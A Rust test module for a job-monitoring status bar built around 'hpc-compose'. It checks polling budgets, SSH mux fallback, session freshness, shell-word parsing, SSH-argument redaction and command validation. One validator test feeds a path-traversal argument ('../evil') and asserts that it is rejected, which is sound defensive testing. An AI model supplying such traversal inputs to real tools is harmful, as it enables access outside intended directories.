        let missing_dir = tmp.path().join("does-not-exist");

        let cfg = BarConfig {
            hpc_compose_bin: "definitely-missing-hpc-compose-binary-xyz".to_string(),
            ..BarConfig::default()
        };

        // Missing project_root classifies as Misconfigured, not Unreachable.
        let missing_root_reg = ProjectsRegistry {
            projects: vec![local_project(&missing_dir)],
        };
        let mis = poll_all_projects(&cfg, &missing_root_reg, &state_dir, false).unwrap();
        assert_eq!(
            mis.snapshot.projects[0].state,
            ProjectPollState::Misconfigured
        );
        assert_eq!(
            mis.snapshot.monitoring_state,
            Some(crate::snapshot::MonitoringState::Misconfigured)
        );
        let note = mis.snapshot.projects[0].note.as_deref().unwrap_or("");
        assert!(note.contains("project folder not found:"), "{note}");

        // Existing project_root with ENOENT binary reports PATH + hpc_compose_bin hint.
        let existing_dir = tmp.path().join("real-proj");
        fs::create_dir_all(&existing_dir).unwrap();
        let missing_bin_reg = ProjectsRegistry {
            projects: vec![local_project(&existing_dir)],
        };
        let missing_bin = poll_all_projects(&cfg, &missing_bin_reg, &state_dir, false).unwrap();
        assert_eq!(
            missing_bin.snapshot.projects[0].state,
            ProjectPollState::Unreachable
        );
        let note = missing_bin.snapshot.projects[0]
            .note
            .as_deref()
            .unwrap_or("");
        assert!(note.contains("not found in PATH"), "{note}");
        assert!(note.contains("hpc_compose_bin"), "{note}");
        assert!(note.contains("config.toml"), "{note}");
    }

    #[cfg(unix)]
    #[test]
    fn run_command_with_timeout_bounds_reader_joins_and_kills_pipe_holding_grandchild() {
        use std::os::unix::fs::PermissionsExt;

        let tmp = tempfile::tempdir().unwrap();
        let script = tmp.path().join("leaky.sh");
        fs::write(&script, "#!/bin/sh\necho ok\n(sleep 30) &\nexit 0\n").unwrap();
        fs::set_permissions(&script, fs::Permissions::from_mode(0o755)).unwrap();

        let t0 = Instant::now();
        let out = run_command_with_timeout(
            Command::new(&script),
            None,
            true,
            Duration::from_millis(150),
        )
        .unwrap();
        assert!(
            t0.elapsed() < Duration::from_secs(5),
            "pipe-holding grandchild must not block run_command_with_timeout"
        );
        assert!(out.timed_out);
    }

    #[cfg(unix)]
    #[test]
    fn poll_budget_prevents_two_slow_projects_from_starving_a_healthy_project_and_carries_forward_unpolled()
     {
        use std::os::unix::fs::PermissionsExt;

        let tmp = tempfile::tempdir().unwrap();
        let state_dir = tmp.path().join("state");
        let slow1 = tmp.path().join("slow1");
        let slow2 = tmp.path().join("slow2");
        let fast = tmp.path().join("fast");
        for dir in [&slow1, &slow2, &fast] {
            fs::create_dir_all(dir).unwrap();
        }

        let fake_bin = tmp.path().join("hpc-compose");
        fs::write(
            &fake_bin,
            "#!/bin/sh\nif [ -f slow ]; then sleep 10; fi\ncat payload.json\n",
        )
        .unwrap();
        fs::set_permissions(&fake_bin, fs::Permissions::from_mode(0o755)).unwrap();

        let write_job = |dir: &Path, id: &str| {
            let payload = serde_json::json!({
                "schema_version": 1,
                "jobs": [{
                    "job_id": id,
                    "scheduler_state": "RUNNING",
                    "scheduler_terminal": false,
                    "attention": { "level": "ok", "headline": "running" },
                    "freshness": { "state": "live" }
                }]
            });
            fs::write(dir.join("payload.json"), payload.to_string()).unwrap();
        };
        write_job(&slow1, "101");
        write_job(&slow2, "102");
        write_job(&fast, "103");

        let mk_proj = |alias: &str, root: &Path| TrackedProject {
            alias: alias.to_string(),
            project_root: root.to_path_buf(),
            compose_file: None,
            profile: None,
            remote: None,
            notify_email_configured: false,
        };
        let registry = ProjectsRegistry {
            projects: vec![
                mk_proj("slow1", &slow1),
                mk_proj("slow2", &slow2),
                mk_proj("fast", &fast),
            ],
        };
        let config = BarConfig {
            hpc_compose_bin: fake_bin.display().to_string(),
            ..BarConfig::default()
        };

        // Baseline all three while fast so slow1/slow2 have jobs to carry forward.
        let baseline = poll_all_projects(&config, &registry, &state_dir, false).unwrap();
        assert_eq!(baseline.snapshot.jobs.len(), 3);

        // Now slow1 and slow2 hang; fast must STILL be polled within the bounded budget!
        fs::write(slow1.join("slow"), "1").unwrap();
        fs::write(slow2.join("slow"), "1").unwrap();
        let lock = StateLock::acquire(&state_dir).unwrap();
        let t0 = Instant::now();
        let outcome = poll_all_projects_with_lock_and_budget(
            &config,
            &registry,
            &state_dir,
            false,
            &lock,
            Duration::from_millis(450),
            Duration::from_secs(30),
        )
        .unwrap();
        let elapsed = t0.elapsed();
        assert!(
            elapsed < Duration::from_secs(3),
            "overall poll budget was exceeded: {elapsed:?}"
        );
        assert_eq!(
            outcome.snapshot.projects[0].state,
            ProjectPollState::Unreachable
        );
        assert_eq!(
            outcome.snapshot.projects[1].state,
            ProjectPollState::Unreachable
        );
        assert_eq!(
            outcome.snapshot.projects[2].state,
            ProjectPollState::Live,
            "healthy third project must not be starved by two slow projects"
        );
        // Slow projects' previous jobs are carried forward as Stale while fast stays Live.
        let card = |id: &str| {
            outcome
                .snapshot
                .jobs
                .iter()
                .find(|j| j.job_id == id)
                .unwrap()
        };
        assert_eq!(card("101").freshness, Freshness::Stale);
        assert_eq!(card("102").freshness, Freshness::Stale);
        assert_eq!(card("103").freshness, Freshness::Live);
    }

    #[cfg(unix)]
    #[test]
    fn poll_summarizes_full_arrays_before_bounding_and_avoids_phantom_alerts_for_dropped_history() {
        use std::os::unix::fs::PermissionsExt;

        let tmp = tempfile::tempdir().unwrap();
        let state_dir = tmp.path().join("state");
        let root = tmp.path().join("proj");
        fs::create_dir_all(&root).unwrap();

        let fake_bin = tmp.path().join("hpc-compose");
        fs::write(&fake_bin, "#!/bin/sh\ncat payload.json\n").unwrap();
        fs::set_permissions(&fake_bin, fs::Permissions::from_mode(0o755)).unwrap();
        let config = BarConfig {
            hpc_compose_bin: fake_bin.display().to_string(),
            ..BarConfig::default()
        };
        let registry = ProjectsRegistry {
            projects: vec![local_project(&root)],
        };

        let now = now_unix();
        // 120 completed array tasks (exceeding MAX_SNAPSHOT_TERMINAL_JOBS = 100) + 1 failed task.
        let mut entries = Vec::new();
        for i in 0..120u64 {
            entries.push(serde_json::json!({
                "job_id": format!("500_{i}"),
                "scheduler_state": "COMPLETED",
                "scheduler_terminal": true,
                "submitted_at": now.saturating_sub(2000) + i,
                "attention": { "level": "completed", "headline": "done" },
                "freshness": { "state": "live" }
            }));
        }
        entries.push(serde_json::json!({
            "job_id": "500_999",
            "scheduler_state": "FAILED",
            "scheduler_terminal": true,
            "submitted_at": now.saturating_sub(100),
            "attention": { "level": "failed", "headline": "boom" },
            "freshness": { "state": "live" }
        }));
        fs::write(
            root.join("payload.json"),
            serde_json::json!({ "schema_version": 1, "jobs": entries }).to_string(),
        )
        .unwrap();

        let first = poll_all_projects(&config, &registry, &state_dir, false).unwrap();
        assert_eq!(
            first.snapshot.jobs.len(),
            crate::snapshot::MAX_SNAPSHOT_TERMINAL_JOBS
        );
        // Array summary MUST reflect all 121 uncapped tasks, NOT just the 100 retained in snapshot.json.
        let failed_card = first
            .snapshot
            .jobs
            .iter()
            .find(|j| j.job_id == "500_999")
            .unwrap();
        assert_eq!(
            failed_card.array_summary.as_deref(),
            Some("array 500 · 121 tasks: 1 failed, 120 completed")
        );

        // Acknowledge the failed task so a previously dropped historical task re-enters
        // the top 100 on the next poll: ZERO phantom alerts may be raised.
        let mut seen = load_seen_state(&state_dir);
        seen.mark_job_seen(None, None, "500_999");
        save_seen_state(&state_dir, &seen).unwrap();

        let second = poll_all_projects(&config, &registry, &state_dir, false).unwrap();
        assert!(
            second.new_transitions.is_empty(),
            "re-entering historical terminal job must not raise phantom alerts: {:?}",
            second.new_transitions
        );
    }

    #[cfg(unix)]
    #[test]
    fn poll_honors_settings_toml_ssh_opts_via_remote_status_with_clean_fallback() {
        use std::os::unix::fs::PermissionsExt;

        let tmp = tempfile::tempdir().unwrap();
        let state_dir = tmp.path().join("state");
        let root = tmp.path().join("proj");
        fs::create_dir_all(root.join(".hpc-compose")).unwrap();
        fs::write(
            root.join(".hpc-compose/settings.toml"),
            "[profiles.haicore]\nssh_opts = [\"-o\", \"ControlPath=~/.ssh/cm-%C\"]\n",
        )
        .unwrap();
        fs::write(
            root.join("payload.json"),
            serde_json::json!({
                "schema_version": 1,
                "jobs": [{
                    "job_id": "701",
                    "scheduler_state": "RUNNING",
                    "scheduler_terminal": false,
                    "attention": { "level": "ok", "headline": "ok" },
                    "freshness": { "state": "live" }
                }]
            })
            .to_string(),
        )
        .unwrap();

        // 1. When `hpc-compose remote status --format json` is supported, bar delegates
        // directly to it without falling back to default-ControlPath ssh -O check.
        let ssh_args_log = tmp.path().join("ssh.args");
        let fake_ssh = tmp.path().join("ssh");
        fs::write(
            &fake_ssh,
            format!(
                "#!/bin/sh\nprintf '%s\\n' \"$*\" >> '{}'\nexit 0\n",
                ssh_args_log.display()
            ),
        )
        .unwrap();
        let fake_bin = tmp.path().join("hpc-compose");
        fs::write(
            &fake_bin,
            r#"#!/bin/sh
if [ "$1" = "remote" ] && [ "$2" = "status" ]; then
  echo '{"schema_version":1,"sessions":[{"profile":"haicore","login_host":"u@haicore.example","authenticated":true,"session_state":"authenticated","freshness":"live"}]}'
  exit 0
fi
cat payload.json
"#,
        )
        .unwrap();
        for script in [&fake_ssh, &fake_bin] {
            fs::set_permissions(script, fs::Permissions::from_mode(0o755)).unwrap();
        }
        let registry = ProjectsRegistry {
            projects: vec![TrackedProject {
                alias: "proj".into(),
                project_root: root.clone(),
                compose_file: None,
                profile: Some("haicore".into()),
                remote: Some("u@haicore.example".into()),
                notify_email_configured: false,
            }],
        };
        let config = BarConfig {
            hpc_compose_bin: fake_bin.display().to_string(),
            ssh_bin: fake_ssh.display().to_string(),
            ..BarConfig::default()
        };

        let via_remote_status = poll_all_projects(&config, &registry, &state_dir, false).unwrap();
        assert_eq!(
            via_remote_status.snapshot.sessions[0].freshness,
            Freshness::Live
        );
        assert_eq!(via_remote_status.snapshot.jobs.len(), 1);
        assert!(
            !ssh_args_log.exists(),
            "remote status handled mux check directly without separate ssh -O check"
        );

        // 2. When `hpc-compose remote status` fails/is unsupported, fallback runs
        // `ssh -O check` WITH the settings.toml `ControlPath=~/.ssh/cm-%C` option!
        fs::write(
            &fake_bin,
            "#!/bin/sh\nif [ \"$1\" = \"remote\" ]; then exit 2; fi\ncat payload.json\n",
        )
        .unwrap();
        let fallback = poll_all_projects(&config, &registry, &state_dir, false).unwrap();
        assert_eq!(fallback.snapshot.sessions[0].freshness, Freshness::Live);
        let ssh_recorded = fs::read_to_string(&ssh_args_log).unwrap();
        assert!(
            ssh_recorded.contains("ControlPath=~/.ssh/cm-%C"),
            "fallback ssh check must honor settings.toml ssh_opts: {ssh_recorded}"
        );
        assert!(
            !ssh_recorded.contains("cm-%r@%h:%p"),
            "fallback ssh check must not override explicit settings ControlPath: {ssh_recorded}"
        );
    }

    #[cfg(unix)]
    #[test]
    fn poll_detects_sign_in_required_after_live_to_stale_to_auth_required() {
        use std::os::unix::fs::PermissionsExt;

        let tmp = tempfile::tempdir().unwrap();
        let state_dir = tmp.path().join("state");
        let root = tmp.path().join("proj");
        fs::create_dir_all(&root).unwrap();
        fs::write(
            root.join("payload.json"),
            serde_json::json!({
                "schema_version": 1,
                "jobs": [{
                    "job_id": "801",
                    "scheduler_state": "RUNNING",
                    "scheduler_terminal": false,
                    "attention": { "level": "ok", "headline": "running" },
                    "freshness": { "state": "live" }
                }]
            })
            .to_string(),
        )
        .unwrap();

        let ssh_exit = tmp.path().join("ssh-exit");
        let fake_ssh = tmp.path().join("ssh");
        fs::write(
            &fake_ssh,
            format!("#!/bin/sh\nexit \"$(cat '{}')\"\n", ssh_exit.display()),
        )
        .unwrap();
        let fail_flag = tmp.path().join("fail");
        let fake_bin = tmp.path().join("hpc-compose");
        fs::write(
            &fake_bin,
            format!(
                "#!/bin/sh\nif [ -f '{}' ]; then echo 'transient error' >&2; exit 2; fi\ncat payload.json\n",
                fail_flag.display()
            ),
        )
        .unwrap();
        for script in [&fake_ssh, &fake_bin] {
            fs::set_permissions(script, fs::Permissions::from_mode(0o755)).unwrap();
        }
        let registry = ProjectsRegistry {
            projects: vec![TrackedProject {
                alias: "proj".into(),
                project_root: root,
                compose_file: None,
                profile: Some("haicore".into()),
                remote: Some("u@haicore.example".into()),
                notify_email_configured: false,
            }],
        };
        let config = BarConfig {
            hpc_compose_bin: fake_bin.display().to_string(),
            ssh_bin: fake_ssh.display().to_string(),
            ..BarConfig::default()
        };

        // Poll 1: Live baseline.
        fs::write(&ssh_exit, "0").unwrap();
        let live = poll_all_projects(&config, &registry, &state_dir, false).unwrap();
        assert_eq!(live.snapshot.sessions[0].freshness, Freshness::Live);

        // Poll 2: Transient fetch failure -> Stale (indefinite).
        fs::write(&fail_flag, "1").unwrap();
        let stale = poll_all_projects(&config, &registry, &state_dir, false).unwrap();
        assert_eq!(stale.snapshot.sessions[0].freshness, Freshness::Stale);
        assert!(stale.new_session_transitions.is_empty());

        // Poll 3: SSH mux expires -> AuthRequired MUST still trigger SignInRequired!
        fs::remove_file(&fail_flag).unwrap();
        fs::write(&ssh_exit, "255").unwrap();
        let expired = poll_all_projects(&config, &registry, &state_dir, false).unwrap();
        assert_eq!(
            expired.snapshot.sessions[0].freshness,
            Freshness::AuthRequired
        );
        assert_eq!(expired.new_session_transitions.len(), 1);
        assert_eq!(
            expired.new_session_transitions[0].kind,
            crate::snapshot::SessionTransitionKind::SignInRequired
        );
    }

    #[cfg(unix)]
    fn write_test_script(path: &Path, body: &str) {
        use std::os::unix::fs::PermissionsExt;

        #[cfg(target_os = "macos")]
        {
            use std::sync::atomic::{AtomicU64, Ordering};
            static TMP_COUNTER: AtomicU64 = AtomicU64::new(0);
            if body.starts_with("#!/bin/sh\n") {
                let cache_dir = std::env::temp_dir().join("hpc-compose-test-trampolines-v1");
                if fs::create_dir_all(&cache_dir).is_ok()
                    && fs::symlink_metadata(&cache_dir)
                        .map(|m| m.is_dir())
                        .unwrap_or(false)
                    && fs::set_permissions(&cache_dir, fs::Permissions::from_mode(0o700)).is_ok()
                {
                    let tramp = cache_dir.join("tramp-sh");
                    if fs::symlink_metadata(&tramp).is_err() {
                        let seq = TMP_COUNTER.fetch_add(1, Ordering::Relaxed);
                        let tmp =
                            cache_dir.join(format!(".tramp-sh.tmp.{}.{seq}", std::process::id()));
                        if fs::write(&tmp, "#!/bin/sh\nexec /bin/sh \"$0.body\" \"$@\"\n").is_ok()
                            && fs::set_permissions(&tmp, fs::Permissions::from_mode(0o755)).is_ok()
                        {
                            let _ =
                                fs::hard_link(&tmp, &tramp).or_else(|_| fs::rename(&tmp, &tramp));
                        }
                        let _ = fs::remove_file(&tmp);
                    }
                    let mut body_os = path.as_os_str().to_os_string();
                    body_os.push(".body");
                    let body_path = PathBuf::from(body_os);
                    if fs::write(&body_path, body).is_ok()
                        && fs::set_permissions(&body_path, fs::Permissions::from_mode(0o644))
                            .is_ok()
                    {
                        let _ = fs::remove_file(path);
                        if fs::hard_link(&tramp, path).is_ok()
                            || std::os::unix::fs::symlink(&tramp, path).is_ok()
                        {
                            return;
                        }
                        let _ = fs::remove_file(&body_path);
                    }
                }
            }
        }
        let _ = fs::remove_file(path);
        fs::write(path, body).unwrap();
        fs::set_permissions(path, fs::Permissions::from_mode(0o755)).unwrap();
    }

    #[test]
    fn split_shell_words_redact_ssh_argv_audit_rotation_and_safe_next_command_edges() {
        // `split_shell_words`: unclosed quotes, double-quote escapes, backslash escapes, trailing \.
        assert_eq!(
            split_shell_words(r#"  "a\"b\\c\$d\`e\xf"  foo\ bar  "#).unwrap(),
            vec![r#"a"b\c$d`e\xf"#, "foo bar"]
        );
        assert_eq!(
            split_shell_words("a\\\nb \"c\\\nd\"").unwrap(),
            vec!["ab", "cd"]
        );
        assert!(split_shell_words("'unclosed").is_err());
        assert!(split_shell_words("\"unclosed\\").is_err());
        assert!(split_shell_words("trailing\\").is_err());

        // `has_control_path_opt` recognizes `-S` and attached `-S/path`.
        assert!(specifies_control_path(&["-S".into(), "/tmp/s".into()]));
        assert!(specifies_control_path(&["-S/tmp/s".into()]));

        // `redact_ssh_argv`: attached `-i`, space-separated `-o IdentityFile /key`, attached `-oIdentityFile=/key`.
        let redacted = redact_ssh_argv(&[
            "-i/secret/id_ed25519".into(),
            "-o".into(),
            "IdentityFile /secret/key2".into(),
            "-oIdentityFile=/secret/key3".into(),
            "-oConnectTimeout=5".into(),
            "host".into(),
        ]);
        assert_eq!(
            redacted,
            vec![
                "-i<redacted>",
                "-o",
                "IdentityFile <redacted>",
                "-oIdentityFile=<redacted>",
                "-oConnectTimeout=5",
                "host",
            ]
        );

        // `rotate_audit_log_if_needed` & `append_audit_entry` defensive branches.
        let tmp = tempfile::tempdir().unwrap();
        rotate_audit_log_if_needed(tmp.path(), &tmp.path().join("missing.jsonl"));
        rotate_audit_log_if_needed(tmp.path(), tmp.path()); // directory -> read_to_string err
        let big_few_lines = tmp.path().join("big_few.jsonl");
        let line = format!("{}\n", "x".repeat(4096));
        fs::write(&big_few_lines, line.repeat(200)).unwrap();
        rotate_audit_log_if_needed(tmp.path(), &big_few_lines);
        assert_eq!(
            fs::read_to_string(&big_few_lines).unwrap().lines().count(),
            200
        );

        // `append_audit_entry` silently returns when `state_dir` cannot be created (is a file).
        let blocking_file = tmp.path().join("not_a_dir");
        fs::write(&blocking_file, "x").unwrap();
        append_audit_entry(
            &blocking_file,
            &AuditLogEntry {
                ts_unix: 1,
                program: "ssh".into(),
                argv: vec![],
                exit_code: None,
                duration_ms: 0,
                note: Some("noop".into()),
            },
        );

        // `safe_next_command`: valid value flags, logs positional, and rejected edge forms.
        assert!(safe_next_command("hpc-compose logs api").is_some());
        assert!(safe_next_command("hpc-compose status --format=json").is_some());
        assert!(
            safe_next_command(
                "hpc-compose watch --watch-mode=tui --hold-on-exit=failure --glyphs=ascii"
            )
            .is_some()
        );
        assert!(safe_next_command("hpc-compose status --").is_none());
        assert!(safe_next_command("hpc-compose status --format=yaml").is_none());
        assert!(safe_next_command("hpc-compose status unexpected_pos").is_none());
        assert!(safe_next_command("hpc-compose logs ../evil").is_none());

        // `mapped_compose_file`, `lexically_normal`, and `project_match_rank` edges.
        let root = tmp.path().join("proj");
        let other = tmp.path().join("other");
        fs::create_dir_all(&root).unwrap();
        fs::create_dir_all(&other).unwrap();
        assert!(mapped_compose_file(Path::new("rel.yaml"), &root, &root, false).is_none());
        assert!(mapped_compose_file(&other.join("compose.yaml"), &other, &root, false).is_none());
        assert_eq!(lexically_normal(Path::new("./a/./b")), PathBuf::from("a/b"));

        let remote_proj_no_cfg = TrackedProject {
            alias: "p".into(),
            project_root: root.clone(),
            compose_file: None,
            profile: None,
            remote: Some("u@cluster".into()),
            notify_email_configured: false,
        };
        let item_top = serde_json::json!({
            "compose_file": "/remote/sub/compose.yaml",
            "submit_dir": "/remote/sub"
        });
        assert_eq!(
            project_match(&item_top, &remote_proj_no_cfg),
            Some(PROJECT_MATCH_DIRECTORY)
        );
        let item_nested = serde_json::json!({
            "compose_file": "/remote/sub/nested/compose.yaml",
            "submit_dir": "/remote/sub"
        });
        assert_eq!(
            project_match(&item_nested, &remote_proj_no_cfg),
            Some(PROJECT_MATCH_ROOT)
        );

        let remote_proj_abs_cfg = TrackedProject {
            compose_file: Some(root.join("train.yaml").display().to_string()),
            ..remote_proj_no_cfg.clone()
        };
        let item_match = serde_json::json!({
            "compose_file": "/remote/sub/train.yaml",
            "submit_dir": "/remote/sub"
        });
        assert_eq!(
            project_match(&item_match, &remote_proj_abs_cfg),
            Some(PROJECT_MATCH_FILE)
        );
        let remote_proj_outside_cfg = TrackedProject {
            compose_file: Some(other.join("outside.yaml").display().to_string()),
            ..remote_proj_no_cfg
        };
        assert_eq!(
            project_match(&item_match, &remote_proj_outside_cfg),
            Some(PROJECT_MATCH_UNVERIFIED)
        );

        let local_proj = TrackedProject {
            alias: "loc".into(),
            project_root: root.clone(),
            compose_file: None,
            profile: None,
            remote: None,
            notify_email_configured: false,
        };
        let item_rel = serde_json::json!({ "compose_file": "relative.yaml" });
        assert_eq!(
            project_match(&item_rel, &local_proj),
            Some(PROJECT_MATCH_UNVERIFIED)
        );
    }

    #[test]
    fn settings_discovery_env_override_and_defaults_ssh_opts_fallback() {
        let tmp = tempfile::tempdir().unwrap();
        let settings_path = tmp.path().join("settings.toml");
        fs::write(
            &settings_path,
            "[defaults]\nssh_opts = [\"-o\", \"ServerAliveInterval=15\"]\n[profiles.gpu]\nremote = \"u@gpu\"\n",
        )
        .unwrap();

        let prev = std::env::var("HPC_COMPOSE_SETTINGS_FILE").ok();
        // SAFETY: nextest runs each unit test in its own process; original value restored below.
        unsafe {
            std::env::set_var("HPC_COMPOSE_SETTINGS_FILE", &settings_path);
        }
        let discovered = discover_project_settings_path(&tmp.path().join("unrelated"));
        unsafe {
            match prev {
                Some(v) => std::env::set_var("HPC_COMPOSE_SETTINGS_FILE", v),
                None => std::env::remove_var("HPC_COMPOSE_SETTINGS_FILE"),
            }
        }
        assert_eq!(discovered.as_deref(), Some(settings_path.as_path()));

        // Profile without `ssh_opts` falls back to `[defaults].ssh_opts`.
        assert_eq!(
            read_settings_ssh_opts(&settings_path, Some("gpu")),
            vec!["-o", "ServerAliveInterval=15"]
        );
        // Missing file and malformed TOML return empty vec.
        assert!(read_settings_ssh_opts(&tmp.path().join("missing.toml"), None).is_empty());
        let bad_toml = tmp.path().join("bad.toml");
        fs::write(&bad_toml, "not = [valid").unwrap();
        assert!(read_settings_ssh_opts(&bad_toml, None).is_empty());
    }

    #[cfg(unix)]
    #[test]
    fn ssh_mux_remote_status_fetch_errors_and_zero_overall_poll_budget() {
        let tmp = tempfile::tempdir().unwrap();
        let state_dir = tmp.path().join("state");
        let root = tmp.path().join("proj");
        fs::create_dir_all(&root).unwrap();

        // `check_ssh_mux_local_with_extra_args` spawn failure -> false + audit entry.
        assert!(!check_ssh_mux_local_with_extra_args(
            "/nonexistent/ssh-bin",
            "u@host.example",
            &[],
            None,
            &state_dir,
            Duration::from_secs(1),
        ));

        // `check_ssh_mux_via_remote_status`: nonexistent project_root, absent mux JSON,
        // unsupported non-JSON output, and spawn error.
        assert_eq!(
            check_ssh_mux_via_remote_status(
                "hpc-compose",
                &tmp.path().join("missing-dir"),
                None,
                "u@host.example",
                None,
                &state_dir,
                Duration::from_secs(1),
            ),
            None
        );

        let fake_absent = tmp.path().join("hpc-absent.sh");
        write_test_script(
            &fake_absent,
            "#!/bin/sh\necho '{\"schema_version\":1,\"sessions\":[{\"authenticated\":false}]}'\n",
        );
        assert_eq!(
            check_ssh_mux_via_remote_status(
                fake_absent.to_str().unwrap(),
                &root,
                Some("gpu"),
                "u@host.example",
                None,
                &state_dir,
                Duration::from_secs(2),
            ),
            Some(false)
        );

        let fake_unsup = tmp.path().join("hpc-unsup.sh");
        write_test_script(&fake_unsup, "#!/bin/sh\necho 'plain text'\n");
        assert_eq!(
            check_ssh_mux_via_remote_status(
                fake_unsup.to_str().unwrap(),
                &root,
                None,
                "u@host.example",
                None,
                &state_dir,
                Duration::from_secs(2),
            ),
            None
        );

        assert_eq!(
            check_ssh_mux_via_remote_status(
                "/nonexistent/hpc-compose-bin",
                &root,
                None,
                "u@host.example",
                None,
                &state_dir,
                Duration::from_secs(1),
            ),
            None
        );

        // `fetch_jobs_json`: missing cwd, non-executable binary spawn error, and bad schema_version.
        let jobs_args = vec!["jobs".to_string(), "list".to_string()];
        let missing_cwd_err = run_hpc_compose_json_with_timeout(
            "hpc-compose",
            &tmp.path().join("no-such-dir"),
            &jobs_args,
            None,
            &state_dir,
            Duration::from_secs(1),
        )
        .unwrap_err();
        assert!(
            missing_cwd_err
                .to_string()
                .contains("project folder not found")
        );

        let non_exec = tmp.path().join("not-exec.sh");
        fs::write(&non_exec, "#!/bin/sh\necho ok\n").unwrap();
        assert!(
            run_hpc_compose_json_with_timeout(
                non_exec.to_str().unwrap(),
                &root,
                &jobs_args,
                None,
                &state_dir,
                Duration::from_secs(1),
            )
            .is_err()
        );

        let bad_schema = tmp.path().join("bad-schema.sh");
        write_test_script(
            &bad_schema,
            "#!/bin/sh\necho '{\"schema_version\":99,\"jobs\":[]}'\n",
        );
        let schema_err = run_hpc_compose_json_with_timeout(
            bad_schema.to_str().unwrap(),
            &root,
            &jobs_args,
            None,
            &state_dir,
            Duration::from_secs(2),
        )
        .unwrap_err();
        assert!(
            schema_err
                .to_string()
                .contains("unsupported hpc-compose schema_version")
        );

        // `run_command_with_timeout` kills a hanging child after 50ms timeout.
        let mut sleep_cmd = Command::new("/bin/sh");
        sleep_cmd.args(["-c", "sleep 5"]);
        let t0 = Instant::now();
        let res =
            run_command_with_timeout(sleep_cmd, None, true, Duration::from_millis(50)).unwrap();
        assert!(res.timed_out);
        assert!(t0.elapsed() < Duration::from_secs(2));

        // Zero overall poll budget exercises budget-exhausted carry-forward for both
        // previously-known jobs (Stale) and previously-empty remote project (Offline).
        let proj_live = tmp.path().join("p1");
        let proj_empty = tmp.path().join("p2");
        fs::create_dir_all(&proj_live).unwrap();
        fs::create_dir_all(&proj_empty).unwrap();
        let fake_ok = tmp.path().join("fake-ok.sh");
        write_test_script(
            &fake_ok,
            r#"#!/bin/sh
echo '{"schema_version":1,"jobs":[{"job_id":"77","scheduler_state":"RUNNING","scheduler_terminal":false,"attention":{"level":"running","headline":"running"},"freshness":{"state":"live"}}]}'
"#,
        );
        let fake_ssh = tmp.path().join("fake-ssh.sh");
        write_test_script(&fake_ssh, "#!/bin/sh\nexit 0\n");

        let cfg = BarConfig {
            hpc_compose_bin: fake_ok.display().to_string(),
            ssh_bin: fake_ssh.display().to_string(),
            keepalive_policy: KeepalivePolicy::WhileJobsActive,
            ..BarConfig::default()
        };
        let reg_seed = ProjectsRegistry {
            projects: vec![TrackedProject {
                alias: "p1".into(),
                project_root: proj_live.clone(),
                compose_file: None,
                profile: Some("gpu".into()),
                remote: Some("u@gpu.example".into()),
                notify_email_configured: false,
            }],
        };
        let _ = poll_all_projects(&cfg, &reg_seed, &state_dir, true).unwrap();

        let reg_two = ProjectsRegistry {
            projects: vec![
                reg_seed.projects[0].clone(),
                TrackedProject {
                    alias: "p2".into(),
                    project_root: proj_empty.clone(),
                    compose_file: None,
                    profile: None,
                    remote: Some("u@other.example".into()),
                    notify_email_configured: true,
                },
            ],
        };
        let lock = StateLock::acquire(&state_dir).unwrap();
        let exhausted = poll_all_projects_with_lock_and_budget(
            &cfg,
            &reg_two,
            &state_dir,
            true,
            &lock,
            Duration::ZERO,
            Duration::from_secs(1),
        )
        .unwrap();
        assert_eq!(exhausted.snapshot.projects.len(), 2);
        assert_eq!(
            exhausted.snapshot.projects[0].state,
            ProjectPollState::Unreachable
        );
        assert_eq!(exhausted.snapshot.sessions[0].freshness, Freshness::Stale);
        assert_eq!(exhausted.snapshot.sessions[1].freshness, Freshness::Offline);
    }
}
